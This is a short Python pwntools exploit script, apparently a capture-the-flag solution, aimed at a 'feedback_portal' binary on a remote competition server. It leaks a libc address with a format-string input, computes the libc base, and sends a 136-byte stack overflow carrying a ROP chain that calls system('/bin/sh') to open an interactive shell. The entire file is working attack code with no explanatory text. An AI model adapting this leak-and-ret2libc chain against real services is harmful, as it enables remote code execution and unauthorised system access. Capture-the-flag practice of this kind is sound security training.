#!/usr/bin/env python3 

from pwn import * 
context.binary = elf=ELF("./feedback_portal_patched",checksec=False)
libc = ELF('libc.so.6',checksec=False)

#p=process(elf.path)
p= remote('offsec.m0lecon.it', 13543)
offset = 136
ret = 0x000000000040101a

p.recvuntil(b"Please enter your name:\n")
p.sendline(b"%9$p")
p.recvuntil(b"Hello, ")
leak = int(p.recvline().strip(),16)
log.info(f"leak = {leak:#x}")

libc.address = leak - libc.sym['_IO_file_setbuf'] - 21
log.info(f"libc base = {libc.address:#x}")
rop=ROP(libc)
binish = next(libc.search(b"/bin/sh\x00"))
system = libc.sym['system']

rdi = rop.find_gadget(["pop rdi", "ret"])[0]

payload = flat(
    b"A" * offset,
    p64(ret),
    p64(rdi),
    p64(binish),
    p64(system)
)

p.recvuntil(b"\nNow leave your feedback:")
p.send(payload)
p.interactive()